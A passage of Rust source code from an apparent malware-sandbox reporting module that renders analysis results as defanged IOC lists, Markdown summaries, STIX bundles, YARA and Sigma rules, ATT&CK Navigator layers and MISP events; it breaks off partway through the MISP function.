#![forbid(unsafe_code)]

use crate::{AnalysisReport, Severity};
use serde_json::{Value, json};
use std::collections::BTreeSet;
use std::fmt::Write as _;
use time::OffsetDateTime;
use time::format_description::well_known::Rfc3339;

/// Defang URL schemes (`http`/`https`) and `.` separators so IOCs cannot be clicked accidentally.
pub fn defang_indicator(raw: &str) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return String::new();
    }

    let bytes = trimmed.as_bytes();
    let mut scheme_fixed = String::with_capacity(trimmed.len() + 8);
    let mut i = 0usize;
    while i < bytes.len() {
        if i + 8 <= bytes.len() && bytes[i..i + 8].eq_ignore_ascii_case(b"https://") {
            scheme_fixed.push_str("hxxps://");
            i += 8;
        } else if i + 7 <= bytes.len() && bytes[i..i + 7].eq_ignore_ascii_case(b"http://") {
            scheme_fixed.push_str("hxxp://");
            i += 7;
        } else if let Some(ch) = trimmed[i..].chars().next() {
            scheme_fixed.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }

    let s_bytes = scheme_fixed.as_bytes();
    let mut out = String::with_capacity(scheme_fixed.len() + 12);
    let mut idx = 0usize;
    while idx < s_bytes.len() {
        if s_bytes[idx] == b'.' {
            let already_bracketed = idx > 0
                && idx + 1 < s_bytes.len()
                && s_bytes[idx - 1] == b'['
                && s_bytes[idx + 1] == b']';
            if already_bracketed {
                out.push('.');
            } else {
                out.push_str("[.]");
            }
            idx += 1;
        } else if let Some(ch) = scheme_fixed[idx..].chars().next() {
            out.push(ch);
            idx += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

/// Defang only URL/domain patterns inside a command line while keeping Windows file paths readable.
fn defang_urls_in_text(raw: &str) -> String {
    raw.split(' ')
        .map(|tok| {
            let lower = tok.to_ascii_lowercase();
            if lower.contains("http://") || lower.contains("https://") {
                defang_indicator(tok)
            } else {
                tok.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// Render SOC-friendly plain text with safely defanged network indicators.
pub fn render_defanged_iocs(report: &AnalysisReport) -> String {
    let mut out = String::new();
    let _ = writeln!(out, "# KineDex Defanged IOC Report");
    let _ = writeln!(out, "Case ID    : {}", report.case_id);
    let _ = writeln!(out, "SHA-256    : {}", report.sample_sha256);
    let _ = writeln!(
        out,
        "Risk Score : {}/100 ({})",
        report.risk_score, report.verdict
    );
    if let Some(corr) = &report.suite_correlation {
        let asph_str = corr
            .asphdex_score
            .map_or_else(|| "N/A".to_string(), |s| format!("{s}/100"));
        let vesp_str = corr
            .vespdex_event_count
            .map_or_else(|| "N/A".to_string(), |n| n.to_string());
        let _ = writeln!(
            out,
            "Suite Score: {}/100 ({}) | AsphDex={asph_str} (behaviorAttached={}) | Banshee IOC={} (behaviorMode={}) | VespDex={vesp_str}",
            corr.combined_score,
            corr.combined_verdict,
            corr.asphdex_behavior_attached,
            corr.banshee_ioc_count,
            corr.banshee_behavior_mode,
        );
    }
    if let Some(imph) = report
        .static_pe
        .as_ref()
        .and_then(|p| p.import_hash.as_deref())
    {
        let _ = writeln!(out, "Import Hash: {imph}");
    }

    let push_section = |buf: &mut String, heading: &str, items: &[String], defang_all: bool| {
        let _ = writeln!(buf, "\n[{heading} ({})]", items.len());
        if items.is_empty() {
            let _ = writeln!(buf, "(yok)");
        } else {
            for item in items {
                let val = if defang_all {
                    defang_indicator(item)
                } else {
                    defang_urls_in_text(item)
                };
                let _ = writeln!(buf, "{val}");
            }
        }
    };

    push_section(&mut out, "Domains / DNS", &report.iocs.domains, true);
    push_section(
        &mut out,
        "Network Endpoints",
        &report.iocs.network_endpoints,
        true,
    );
    push_section(&mut out, "HTTP Requests", &report.iocs.http_requests, false);
    push_section(&mut out, "TLS JA3 Hashes", &report.iocs.ja3_hashes, false);
    push_section(&mut out, "TLS JA4 Hashes", &report.iocs.ja4_hashes, false);
    push_section(
        &mut out,
        "Mutexes & Named Pipes",
        &report.iocs.mutexes_and_pipes,
        false,
    );
    push_section(&mut out, "Dropped Files", &report.iocs.dropped_files, false);
    push_section(&mut out, "Registry Keys", &report.iocs.registry_keys, false);
    push_section(&mut out, "Commands", &report.iocs.commands, false);
    out
}

/// Render a GitHub/SOC ticket-ready Markdown analysis summary.
pub fn render_markdown_summary(report: &AnalysisReport) -> String {
    let mut out = String::new();
    let _ = writeln!(out, "# KineDex Analiz Özeti — `{}`\n", report.case_id);
    let _ = writeln!(out, "- **SHA-256:** `{}`", report.sample_sha256);
    let _ = writeln!(out, "- **Boyut:** {} bayt", report.sample_size_bytes);
    let _ = writeln!(
        out,
        "- **Dinamik Risk Skoru:** `{}/100` — {}",
        report.risk_score, report.verdict
    );
    if let Some(dp) = &report.dynamic_profile {
        let _ = writeln!(
            out,
            "- **Çalışma Profili:** süre=`{}s` · max_bekleme=`{}s` · alt_süreç=`{}` · derinlik=`{}` · ETW=`{}` · Agent=`{}` · NetSink=`{}` · Sim=`{}`",
            dp.observed_span_secs,
            dp.max_idle_gap_secs,
            dp.child_process_count,
            dp.max_process_tree_depth,
            dp.etw_events,
            dp.agent_events,
            dp.net_sink_events,
            dp.sim_events
        );
    }
    if let Some(corr) = &report.suite_correlation {
        let cov = corr.asphdex_yara_coverage.as_deref().unwrap_or("-");
        let mitre = if corr.asphdex_mitre_techniques.is_empty() {
            "-".to_string()
        } else {
            corr.asphdex_mitre_techniques.join(", ")
        };
        let vesp = corr
            .vespdex_event_count
            .map(|n| {
                format!(
                    " · VespDex=`{n} olay` (ilişkisiz=`{}`)",
                    corr.vespdex_unattributed_events.unwrap_or(0)
                )
            })
            .unwrap_or_default();
        let asph_str = corr
            .asphdex_score
            .map_or_else(|| "N/A".to_string(), |s| format!("{s}/100"));
        let _ = writeln!(
            out,
            "- **Birleşik Dex Suite Skoru:** `{}/100` ({}) · AsphDex=`{asph_str}` (yaraCoverage=`{cov}`, behavior=`{}`, mitre=`{mitre}`) · Banshee IOC=`{}` (behaviorMode=`{}`){vesp}",
            corr.combined_score,
            corr.combined_verdict,
            corr.asphdex_behavior_attached,
            corr.banshee_ioc_count,
            corr.banshee_behavior_mode
        );
    }
    if let Some(bin) = &report.non_pe_binary {
        let ep = bin.entry_point.as_deref().unwrap_or("-");
        let notes_str = if bin.notes.is_empty() {
            String::new()
        } else {
            format!(", notes=`{}`", bin.notes.join(", "))
        };
        let _ = writeln!(
            out,
            "- **Statik İkili Başlık ({}):** arch=`{}` ({}-bit {}), entry=`{}`, sections/cmds=`{}`{notes_str}",
            bin.format, bin.arch, bin.bits, bin.kind, ep, bin.section_count
        );
    }
    if let Some(pe) = &report.static_pe {
        let total_fns: usize = pe.imports.iter().map(|d| d.functions.len()).sum();
        let delay_fns: usize = pe.delay_imports.iter().map(|d| d.functions.len()).sum();
        let _ = writeln!(
            out,
            "- **Statik PE:** is_pe=`{}`, arch=`{}`, entropy=`{:.2}`, imports=`{} DLL / {} fn`, delay_imports=`{} DLL / {} fn`, exports=`{}`, authenticode=`{}`, overlay=`{} B`, ASLR=`{}`, DEP/NX=`{}`, CFG=`{}`",
            pe.is_pe,
            pe.arch,
            pe.file_entropy,
            pe.imports.len(),
            total_fns,
            pe.delay_imports.len(),
            delay_fns,
            pe.exports.len(),
            pe.has_authenticode,
            pe.overlay_bytes,
            pe.mitigations.aslr,
            pe.mitigations.dep_nx,
            pe.mitigations.cfg
        );
        if let Some(signer) = &pe.authenticode_signer {
            let _ = writeln!(out, "- **Authenticode İmzacı:** `{signer}`");
        }
        if let Some(ep_sec) = &pe.ep_section {
            let _ = writeln!(
                out,
                "- **Entry Point Section:** `{ep_sec}` (dışı/kod-dışı=`{}`)",
                pe.ep_outside_code_section
            );
        } else if pe.ep_outside_code_section {
            let _ = writeln!(out, "- **Entry Point:** Kod bölümü dışında (şüpheli)");
        }
        if !pe.rwx_sections.is_empty() {
            let _ = writeln!(
                out,
                "- **RWX Sections:** `{}`",
                pe.rwx_sections.join("`, `")
            );
        }
        if let Some(payload_kind) = &pe.overlay_payload_type {
            let _ = writeln!(
                out,
                "- **Overlay Yük İmzası:** `{payload_kind}` ({} B)",
                pe.overlay_bytes
            );
        }
        if !pe.truncated_sections.is_empty() {
            let _ = writeln!(
                out,
                "- **Kesik Bölümler (EOF Dışı):** `{}`",
                pe.truncated_sections.join("`, `")
            );
        }
        if let Some(masq) = &pe.masquerade_hint {
            let _ = writeln!(out, "- **Kimlik Taklidi (Masquerading):** `{masq}`");
        }
        if let Some(imph) = &pe.import_hash {
            let _ = writeln!(out, "- **Import Hash:** `{imph}`");
        }
        if let Some(claimed) = pe.claimed_checksum {
            let status = match pe.computed_checksum {
                Some(calc) if calc == claimed => format!("0x{claimed:08x} (Geçerli)"),
                Some(calc) => format!("0x{claimed:08x} != hesaplanan 0x{calc:08x} (Uyumsuz!)"),
                None => format!("0x{claimed:08x}"),
            };
            let _ = writeln!(out, "- **PE CheckSum:** `{status}`");
        }
        if !pe.forwarded_exports.is_empty() {
            let _ = writeln!(
                out,
                "- **Export Forwarder'lar ({}):** `{}`",
                pe.forwarded_exports.len(),
                pe.forwarded_exports.join("`, `")
            );
        }
    }
    if let Some(lnk) = &report.static_lnk {
        let _ = writeln!(
            out,
            "- **Windows Kısayol (LNK):** hedef=`{}` · argümanlar=`{}` · çalışma=`{}` · pencere=`{}`",
            lnk.target_path
                .as_deref()
                .or(lnk.relative_path.as_deref())
                .unwrap_or("-"),
            lnk.arguments.as_deref().unwrap_or("-"),
            lnk.working_dir.as_deref().unwrap_or("-"),
            lnk.show_command.as_deref().unwrap_or("-")
        );
    }
    if !report.capabilities.is_empty() {
        let _ = writeln!(
            out,
            "- **Yetenekler:** `{}`",
            report.capabilities.join("`, `")
        );
    }
    if !report.tags.is_empty() {
        let _ = writeln!(out, "- **Etiketler:** `{}`", report.tags.join("`, `"));
    }
    if !report.kill_chain.is_empty() {
        let chain: Vec<String> = report
            .kill_chain
            .iter()
            .map(|st| format!("{} ({})", st.tactic, st.finding_count))
            .collect();
        let _ = writeln!(out, "- **Kill-Chain:** {}", chain.join(" -> "));
    }
    if !report.score_breakdown.is_empty() {
        let _ = writeln!(
            out,
            "\n## Risk Skoru Dağılımı ({})\n",
            report.score_breakdown.len()
        );
        let _ = writeln!(
            out,
            "| Kural | Kategori | Şiddet | Ağırlık | MITRE ATT&CK |"
        );
        let _ = writeln!(out, "|---|---|---|---|---|");
        for item in &report.score_breakdown {
            let _ = writeln!(
                out,
                "| `{}` | {} | {} | +{} | {} |",
                item.rule_id,
                item.category,
                item.severity.label(),
                item.weight,
                item.mitre_technique
            );
        }
    }

    let _ = writeln!(
        out,
        "\n## MITRE ATT&CK Bulguları ({})\n",
        report.findings.len()
    );
    if report.findings.is_empty() {
        let _ = writeln!(out, "_Davranışsal kural tetiklenmedi._");
    } else {
        let _ = writeln!(out, "| Şiddet | Kural | MITRE ATT&CK | Başlık |");
        let _ = writeln!(out, "|---|---|---|---|");
        for f in &report.findings {
            let _ = writeln!(
                out,
                "| {} | `{}` | {} | {} |",
                f.severity.label(),
                f.rule_id,
                f.mitre_technique,
                f.title
            );
        }
    }

    let _ = writeln!(out, "\n## Defanged IOC Özeti");
    for (label, items, defang_all) in [
        ("Domainler", &report.iocs.domains, true),
        ("Ağ Bağlantıları", &report.iocs.network_endpoints, true),
        ("HTTP İstekleri", &report.iocs.http_requests, false),
        ("TLS JA3 Parmak İzleri", &report.iocs.ja3_hashes, false),
        ("TLS JA4 Parmak İzleri", &report.iocs.ja4_hashes, false),
        ("Mutex & Named Pipes", &report.iocs.mutexes_and_pipes, false),
        ("Bırakılan Dosyalar", &report.iocs.dropped_files, false),
        ("Registry Anahtarları", &report.iocs.registry_keys, false),
        ("Çalıştırılan Komutlar", &report.iocs.commands, false),
    ] {
        let _ = writeln!(out, "\n### {label} ({})", items.len());
        if items.is_empty() {
            let _ = writeln!(out, "- _(yok)_");
        } else {
            for item in items {
                let text = if defang_all {
                    defang_indicator(item)
                } else {
                    defang_urls_in_text(item)
                };
                let _ = writeln!(out, "- `{text}`");
            }
        }
    }
    if !report.console_preview.is_empty() {
        let _ = writeln!(
            out,
            "\n## Örnek Konsol Çıktısı ({})\n",
            report.console_preview.len()
        );
        for line in &report.console_preview {
            let _ = writeln!(out, "- `{}`", defang_urls_in_text(line));
        }
    }
    out
}

/// Export findings and indicators as a valid STIX 2.1 JSON bundle.
pub fn render_stix_bundle(report: &AnalysisReport) -> String {
    let now = OffsetDateTime::now_utc()
        .format(&Rfc3339)
        .unwrap_or_else(|_| "2026-11-24T00:00:00Z".to_string());

    let malware_id = deterministic_stix_id("malware", &format!("malware|{}", report.sample_sha256));
    let mut objects: Vec<Value> = Vec::new();

    objects.push(json!({
        "type": "malware",
        "spec_version": "2.1",
        "id": malware_id,
        "created": now,
        "modified": now,
        "name": report.case_id,
        "description": format!(
            "KineDex analyzed Windows sample (sha256={}, risk={}/100, verdict={})",
            report.sample_sha256, report.risk_score, report.verdict
        ),
        "is_family": false,
        "malware_types": ["unknown"],
        "labels": report.tags
    }));

    // SHA-256 file indicator
    let hash_ind_id =
        deterministic_stix_id("indicator", &format!("sha256|{}", report.sample_sha256));
    let sha_escaped = escape_stix_value(&report.sample_sha256);
    objects.push(json!({
        "type": "indicator",
        "spec_version": "2.1",
        "id": hash_ind_id,
        "created": now,
        "modified": now,
        "name": format!("Sample SHA-256 ({})", report.case_id),
        "pattern": format!("[file:hashes.'SHA-256' = '{sha_escaped}']"),
        "pattern_type": "stix",
        "valid_from": now,
        "indicator_types": ["malicious-activity"]
    }));
    objects.push(stix_relationship(
        &hash_ind_id,
        &malware_id,
        "indicates",
        &now,
    ));

    // Domain indicators
    for domain in &report.iocs.domains {
        let ind_id = deterministic_stix_id("indicator", &format!("domain|{domain}"));
        let dom_esc = escape_stix_value(domain);
        objects.push(json!({
            "type": "indicator",
            "spec_version": "2.1",
            "id": ind_id,
            "created": now,
            "modified": now,
            "name": format!("DNS Query: {domain}"),
            "pattern": format!("[domain-name:value = '{dom_esc}']"),
            "pattern_type": "stix",
            "valid_from": now,
            "indicator_types": ["malicious-activity"]
        }));
        objects.push(stix_relationship(&ind_id, &malware_id, "indicates", &now));
    }

    // Network endpoint indicators
    for ep in &report.iocs.network_endpoints {
        let host = ep.split(':').next().unwrap_or(ep.as_str()).trim();
        if host.is_empty() {
            continue;
        }
        let ind_id = deterministic_stix_id("indicator", &format!("endpoint|{ep}"));
        let host_esc = escape_stix_value(host);
        let pattern = if host.parse::<std::net::Ipv4Addr>().is_ok() {
            format!("[ipv4-addr:value = '{host_esc}']")
        } else {
            format!("[domain-name:value = '{host_esc}']")
        };
        objects.push(json!({
            "type": "indicator",
            "spec_version": "2.1",
            "id": ind_id,
            "created": now,
            "modified": now,
            "name": format!("Network Endpoint: {ep}"),
            "pattern": pattern,
            "pattern_type": "stix",
            "valid_from": now,
            "indicator_types": ["malicious-activity"]
        }));
        objects.push(stix_relationship(&ind_id, &malware_id, "indicates", &now));
    }

    // MITRE ATT&CK attack-patterns
    let mut seen_techniques = BTreeSet::new();
    for f in &report.findings {
        let tech_id = f
            .mitre_technique
            .split_whitespace()
            .next()
            .unwrap_or(&f.rule_id);
        if !seen_techniques.insert(tech_id.to_string()) {
            continue;
        }
        let ap_id = deterministic_stix_id("attack-pattern", &format!("mitre|{tech_id}"));
        let ext_refs = if tech_id.starts_with('T') {
            json!([{
                "source_name": "mitre-attack",
                "external_id": tech_id
            }])
        } else {
            json!([])
        };
        objects.push(json!({
            "type": "attack-pattern",
            "spec_version": "2.1",
            "id": ap_id,
            "created": now,
            "modified": now,
            "name": format!("{tech_id} - {}", f.title),
            "description": format!("Triggered rule {}: {}", f.rule_id, f.mitre_technique),
            "external_references": ext_refs
        }));
        objects.push(stix_relationship(&malware_id, &ap_id, "uses", &now));
    }

    let bundle_id = deterministic_stix_id("bundle", &format!("bundle|{}", report.case_id));
    let bundle = json!({
        "type": "bundle",
        "id": bundle_id,
        "spec_version": "2.1",
        "objects": objects
    });
    serde_json::to_string_pretty(&bundle).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

fn stix_relationship(source: &str, target: &str, rel_type: &str, timestamp: &str) -> Value {
    let rel_id = deterministic_stix_id("relationship", &format!("{source}|{rel_type}|{target}"));
    json!({
        "type": "relationship",
        "spec_version": "2.1",
        "id": rel_id,
        "created": timestamp,
        "modified": timestamp,
        "relationship_type": rel_type,
        "source_ref": source,
        "target_ref": target
    })
}

fn escape_stix_value(val: &str) -> String {
    val.replace('\\', "\\\\").replace('\'', "\\'")
}

fn deterministic_stix_id(prefix: &str, seed: &str) -> String {
    let mut h1: u64 = 0xcbf2_9ce4_8422_2325;
    let mut h2: u64 = 0x9e37_79b9_7f4a_7c15;
    for (idx, &b) in seed.as_bytes().iter().enumerate() {
        h1 ^= u64::from(b);
        h1 = h1.wrapping_mul(0x0100_0000_01b3);
        h2 ^= u64::from(b).wrapping_add(idx as u64);
        h2 = h2.wrapping_mul(0xff51_afd7_ed55_8ccd);
    }
    // SplitMix64 finalizer
    let mix = |mut z: u64| -> u64 {
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    };
    let a = mix(h1).to_be_bytes();
    let b = mix(h2).to_be_bytes();
    let mut bytes = [0u8; 16];
    bytes[..8].copy_from_slice(&a);
    bytes[8..].copy_from_slice(&b);
    // RFC 4122 UUID v4 version & variant bits
    bytes[6] = (bytes[6] & 0x0f) | 0x40;
    bytes[8] = (bytes[8] & 0x3f) | 0x80;

    format!(
        "{prefix}--{:02x}{:02x}{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}",
        bytes[0],
        bytes[1],
        bytes[2],
        bytes[3],
        bytes[4],
        bytes[5],
        bytes[6],
        bytes[7],
        bytes[8],
        bytes[9],
        bytes[10],
        bytes[11],
        bytes[12],
        bytes[13],
        bytes[14],
        bytes[15]
    )
}

fn normalize_yara_endpoint(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if let Some(rest) = trimmed.strip_prefix("tls-sni:") {
        let host = rest.split_whitespace().next().unwrap_or("").trim();
        return (!host.is_empty()).then(|| host.to_string());
    }
    if let Some(rest) = trimmed.strip_prefix("http ") {
        let mut parts = rest.split_whitespace();
        let _method = parts.next();
        let target = parts.next().unwrap_or("").trim();
        return (!target.is_empty()).then(|| target.to_string());
    }
    for socks_prefix in ["socks5:connect target=", "socks4:connect target="] {
        if let Some(rest) = trimmed.strip_prefix(socks_prefix) {
            let target = rest.split_whitespace().next().unwrap_or("").trim();
            let host = target.rsplit_once(':').map_or(target, |(h, _)| h);
            return (!host.is_empty()).then(|| host.to_string());
        }
    }
    if trimmed.starts_with("bin:") {
        return None;
    }
    if !trimmed.contains(' ')
        && let Some((host, port)) = trimmed.rsplit_once(':')
        && port.chars().all(|c| c.is_ascii_digit())
        && host.parse::<std::net::Ipv4Addr>().is_ok()
    {
        return Some(host.to_string());
    }
    (!trimmed.is_empty()).then(|| trimmed.to_string())
}

fn normalize_yara_observable(raw: &str) -> Option<String> {
    let mut s = raw.split(" [sha256=").next().unwrap_or(raw).trim();
    for prefix in ["Tor Onion DNS: ", "DNS Tunneling: ", "DNS: ", "NET: "] {
        if let Some(rest) = s.strip_prefix(prefix) {
            s = rest.trim();
        }
    }
    if let Some(no_paren) = s.strip_suffix(')')
        && let Some((head, count_part)) = no_paren.rsplit_once(" (x")
        && !count_part.is_empty()
        && count_part.chars().all(|c| c.is_ascii_digit())
    {
        s = head.trim();
    }

    const SYNTHETIC_PREFIXES: &[&str] = &[
        "file_entropy=",
        "overlay_bytes=",
        "overlay_payload=",
        "section=",
        "packer sections:",
        "empty-raw executable section:",
        "truncated sections past EOF:",
        "Unsigned PE claims ",
        "socks5:",
        "socks4:",
        "bin:",
        "Signature:",
        "Managed .NET CLR + ",
        "EntryPoint outside ",
        "Process injection API chain",
        "RWX sections (",
        "TLS Callback Directory",
        "Delphi classic forged",
        "Pre-1995 suspicious",
        "Future (>2035)",
        "AES ",
        "ChaCha20 ",
        "SHA-256 Constants",
    ];
    if SYNTHETIC_PREFIXES.iter().any(|p| s.starts_with(p)) {
        return None;
    }

    let clean: String = s
        .chars()
        .filter(|c| c.is_ascii() && !c.is_ascii_control())
        .collect();
    let final_str = clean.trim();
    if (4..=120).contains(&final_str.len()) {
        Some(final_str.to_string())
    } else {
        None
    }
}

/// Generate a starter YARA detection rule (`rule.yar`) from static & dynamic analysis artifacts.
pub fn render_yara_rule(report: &AnalysisReport) -> String {
    let ident = sanitize_yara_ident(&report.case_id);
    let mut mitre_ids = BTreeSet::new();
    for f in &report.findings {
        if let Some(id) = f.mitre_technique.split_whitespace().next()
            && !id.is_empty()
        {
            mitre_ids.insert(id.to_string());
        }
    }
    let mitre_csv = mitre_ids.into_iter().collect::<Vec<_>>().join(", ");

    let mut candidate_strings: BTreeSet<String> = BTreeSet::new();
    let mut push_clean = |raw: &str| {
        if candidate_strings.len() >= 16 {
            return;
        }
        if let Some(obs) = normalize_yara_observable(raw) {
            candidate_strings.insert(obs);
        }
    };

    for d in &report.iocs.domains {
        push_clean(d);
    }
    for ep in &report.iocs.network_endpoints {
        if let Some(norm) = normalize_yara_endpoint(ep) {
            push_clean(&norm);
        }
    }
    for mutx in &report.iocs.mutexes_and_pipes {
        push_clean(mutx);
    }
    for file in &report.iocs.dropped_files {
        let base = file.split(" [sha256=").next().unwrap_or(file).trim();
        let fname = std::path::Path::new(base)
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or(base);
        push_clean(fname);
    }
    for reg in &report.iocs.registry_keys {
        let key_part = reg.split(" = ").next().unwrap_or(reg);
        push_clean(key_part);
    }
    if let Some(pe) = &report.static_pe {
        if let Some(pdb) = &pe.pdb_path {
            let fname = std::path::Path::new(pdb)
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or(pdb);
            push_clean(fname);
        }
        for dll in &pe.delay_imports {
            push_clean(&dll.dll);
        }
    }
    for f in &report.findings {
        for ev in &f.evidence {
            push_clean(ev);
        }
    }

    let mut out = String::new();
    let _ = writeln!(out, "rule {ident} {{");
    let _ = writeln!(out, "    meta:");
    let _ = writeln!(
        out,
        "        description = \"Auto-generated YARA rule from KineDex sandbox run\""
    );
    let _ = writeln!(out, "        author = \"KineDex Auto-Generator\"");
    let _ = writeln!(
        out,
        "        case_id = \"{}\"",
        escape_yara_string(&report.case_id)
    );
    let _ = writeln!(
        out,
        "        sha256 = \"{}\"",
        escape_yara_string(&report.sample_sha256)
    );
    let _ = writeln!(out, "        risk_score = {}", report.risk_score);
    let _ = writeln!(
        out,
        "        verdict = \"{}\"",
        escape_yara_string(&report.verdict)
    );
    if let Some(imph) = report
        .static_pe
        .as_ref()
        .and_then(|p| p.import_hash.as_deref())
    {
        let _ = writeln!(out, "        imphash = \"{}\"", escape_yara_string(imph));
    }
    if !mitre_csv.is_empty() {
        let _ = writeln!(
            out,
            "        mitre = \"{}\"",
            escape_yara_string(&mitre_csv)
        );
    }
    if !report.tags.is_empty() {
        let _ = writeln!(
            out,
            "        tags = \"{}\"",
            escape_yara_string(&report.tags.join(", "))
        );
    }

    let strings_vec: Vec<String> = candidate_strings.into_iter().collect();
    if !strings_vec.is_empty() {
        let _ = writeln!(out, "\n    strings:");
        for (idx, val) in strings_vec.iter().enumerate() {
            let _ = writeln!(
                out,
                "        $s{} = \"{}\" ascii wide nocase",
                idx + 1,
                escape_yara_string(val)
            );
        }
    }

    let is_pe = report.static_pe.as_ref().is_some_and(|p| p.is_pe);
    let condition = if strings_vec.is_empty() {
        if is_pe {
            "uint16(0) == 0x5A4D and filesize > 0".to_string()
        } else {
            "filesize > 0".to_string()
        }
    } else {
        let threshold = strings_vec.len().clamp(1, 2);
        if is_pe {
            format!("uint16(0) == 0x5A4D and filesize < 25MB and {threshold} of them")
        } else {
            format!("filesize < 25MB and {threshold} of them")
        }
    };
    let _ = writeln!(out, "\n    condition:\n        {condition}");
    let _ = writeln!(out, "}}");
    out
}

/// Generate a Sigma YAML detection rule (`sigma-rule.yml`) from behavioral & network telemetry.
pub fn render_sigma_rule(report: &AnalysisReport) -> String {
    let sigma_id_prefixed = deterministic_stix_id("sigma", &report.case_id);
    let sigma_uuid = sigma_id_prefixed
        .strip_prefix("sigma--")
        .unwrap_or(&sigma_id_prefixed);
    let level = match report.risk_score {
        80..=100 => "critical",
        60..=79 => "high",
        30..=59 => "medium",
        _ => "low",
    };

    let mut tags = BTreeSet::new();
    for f in &report.findings {
        if let Some(id) = f.mitre_technique.split_whitespace().next()
            && id.starts_with('T')
        {
            tags.insert(format!("attack.{}", id.to_ascii_lowercase()));
        }
    }
    for cap_tag in &report.tags {
        tags.insert(format!("kinedex.{cap_tag}"));
    }

    let cmds: Vec<String> = report
        .iocs
        .commands
        .iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .take(8)
        .collect();
    let domains: Vec<String> = report
        .iocs
        .domains
        .iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .take(8)
        .collect();

    let mut out = String::new();
    let _ = writeln!(
        out,
        "title: {}",
        escape_yaml_single(&format!(
            "KineDex Behavioral Detection - {}",
            report.case_id
        ))
    );
    let _ = writeln!(out, "id: {sigma_uuid}");
    let _ = writeln!(out, "status: experimental");
    let _ = writeln!(
        out,
        "description: {}",
        escape_yaml_single(&format!(
            "Auto-generated Sigma rule from KineDex sandbox run (sha256={}, risk={}/100)",
            report.sample_sha256, report.risk_score
        ))
    );
    let _ = writeln!(out, "author: KineDex Auto-Generator");
    let _ = writeln!(out, "logsource:");
    let _ = writeln!(out, "    category: process_creation");
    let _ = writeln!(out, "    product: windows");
    let _ = writeln!(out, "detection:");
    if !cmds.is_empty() {
        let _ = writeln!(out, "    selection_cmd:");
        let _ = writeln!(out, "        CommandLine|contains:");
        for cmd in &cmds {
            let _ = writeln!(out, "            - {}", escape_yaml_single(cmd));
        }
    }
    if !domains.is_empty() {
        let _ = writeln!(out, "    selection_dns:");
        let _ = writeln!(out, "        QueryName|contains:");
        for dom in &domains {
            let _ = writeln!(out, "            - {}", escape_yaml_single(dom));
        }
    }
    let condition = match (cmds.is_empty(), domains.is_empty()) {
        (false, false) => "1 of selection_*",
        (false, true) => "selection_cmd",
        (true, false) => "selection_dns",
        (true, true) => {
            let _ = writeln!(out, "    selection_sha:");
            let _ = writeln!(
                out,
                "        Hashes|contains: {}",
                escape_yaml_single(&report.sample_sha256)
            );
            "selection_sha"
        }
    };
    let _ = writeln!(out, "    condition: {condition}");
    let _ = writeln!(out, "falsepositives:\n    - Unknown");
    let _ = writeln!(out, "level: {level}");
    if !tags.is_empty() {
        let _ = writeln!(out, "tags:");
        for tag in tags {
            let _ = writeln!(out, "    - {tag}");
        }
    }
    out
}

/// Export detected MITRE ATT&CK techniques as an ATT&CK Navigator v4.5 enterprise layer (`attack-layer.json`).
pub fn render_attack_navigator_layer(report: &AnalysisReport) -> String {
    use std::collections::BTreeMap;

    let mut grouped: BTreeMap<String, (crate::Severity, Vec<String>, Vec<String>)> =
        BTreeMap::new();
    for f in &report.findings {
        let Some(tech_id) = f
            .mitre_technique
            .split_whitespace()
            .next()
            .filter(|id| id.starts_with('T'))
        else {
            continue;
        };
        let entry = grouped
            .entry(tech_id.to_string())
            .or_insert_with(|| (f.severity, Vec::new(), Vec::new()));
        if f.severity > entry.0 {
            entry.0 = f.severity;
        }
        if !entry.1.contains(&f.rule_id) {
            entry.1.push(f.rule_id.clone());
        }
        for ev in f.evidence.iter().take(3) {
            if entry.2.len() < 4 && !entry.2.contains(ev) {
                entry.2.push(ev.clone());
            }
        }
    }

    let techniques: Vec<Value> = grouped
        .into_iter()
        .map(|(tech_id, (sev, rules, evs))| {
            let (score, color) = match sev {
                crate::Severity::Critical => (100u8, "#ff4d4f"),
                crate::Severity::High => (75u8, "#fa8c16"),
                crate::Severity::Medium => (50u8, "#fadb14"),
                crate::Severity::Low => (25u8, "#40a9ff"),
                crate::Severity::Info => (10u8, "#82998a"),
            };
            let comment = format!("Rules: {} | Evidence: {}", rules.join(", "), evs.join("; "));
            json!({
                "techniqueID": tech_id,
                "score": score,
                "color": color,
                "comment": comment,
                "enabled": true,
                "showSubtechniques": true
            })
        })
        .collect();

    let layer = json!({
        "name": format!("KineDex — {}", report.case_id),
        "versions": {
            "attack": "15",
            "navigator": "4.9.5",
            "layer": "4.5"
        },
        "domain": "enterprise-attack",
        "description": format!(
            "KineDex dynamic sandbox analysis (sha256={}, risk={}/100, verdict={})",
            report.sample_sha256, report.risk_score, report.verdict
        ),
        "filters": {
            "platforms": ["Windows"]
        },
        "sorting": 3,
        "layout": {
            "layout": "side",
            "aggregateFunction": "max",
            "showID": true,
            "showName": true
        },
        "hideDisabled": false,
        "techniques": techniques,
        "gradient": {
            "colors": ["#40a9ff", "#fadb14", "#ff4d4f"],
            "minValue": 0,
            "maxValue": 100
        }
    });
    serde_json::to_string_pretty(&layer).unwrap_or_else(|_| "{}".to_string()) + "\n"
}

/// Export sample hashes, network indicators, host artifacts, and MITRE tags as MISP Event JSON.
pub fn render_misp_event(report: &AnalysisReport) -> String {
    let today = OffsetDateTime::now_utc().date().to_string();
    let threat_level_id = match report.risk_score {
        70..=100 => "1",
        35..=69 => "2",
        1..=34 => "3",
        _ => "4",
    };

    let mut attributes: Vec<Value> = Vec::new();
    let mut push_attr =
        |category: &str, attr_type: &str, value: &str, comment: &str, to_ids: bool| {
            if value.trim().is_empty() {
                return;
            }
            attributes.push(json!({
            "uuid": deterministic_stix_id("misp-attr", &format!("{category}|{attr_type}|{value}"))
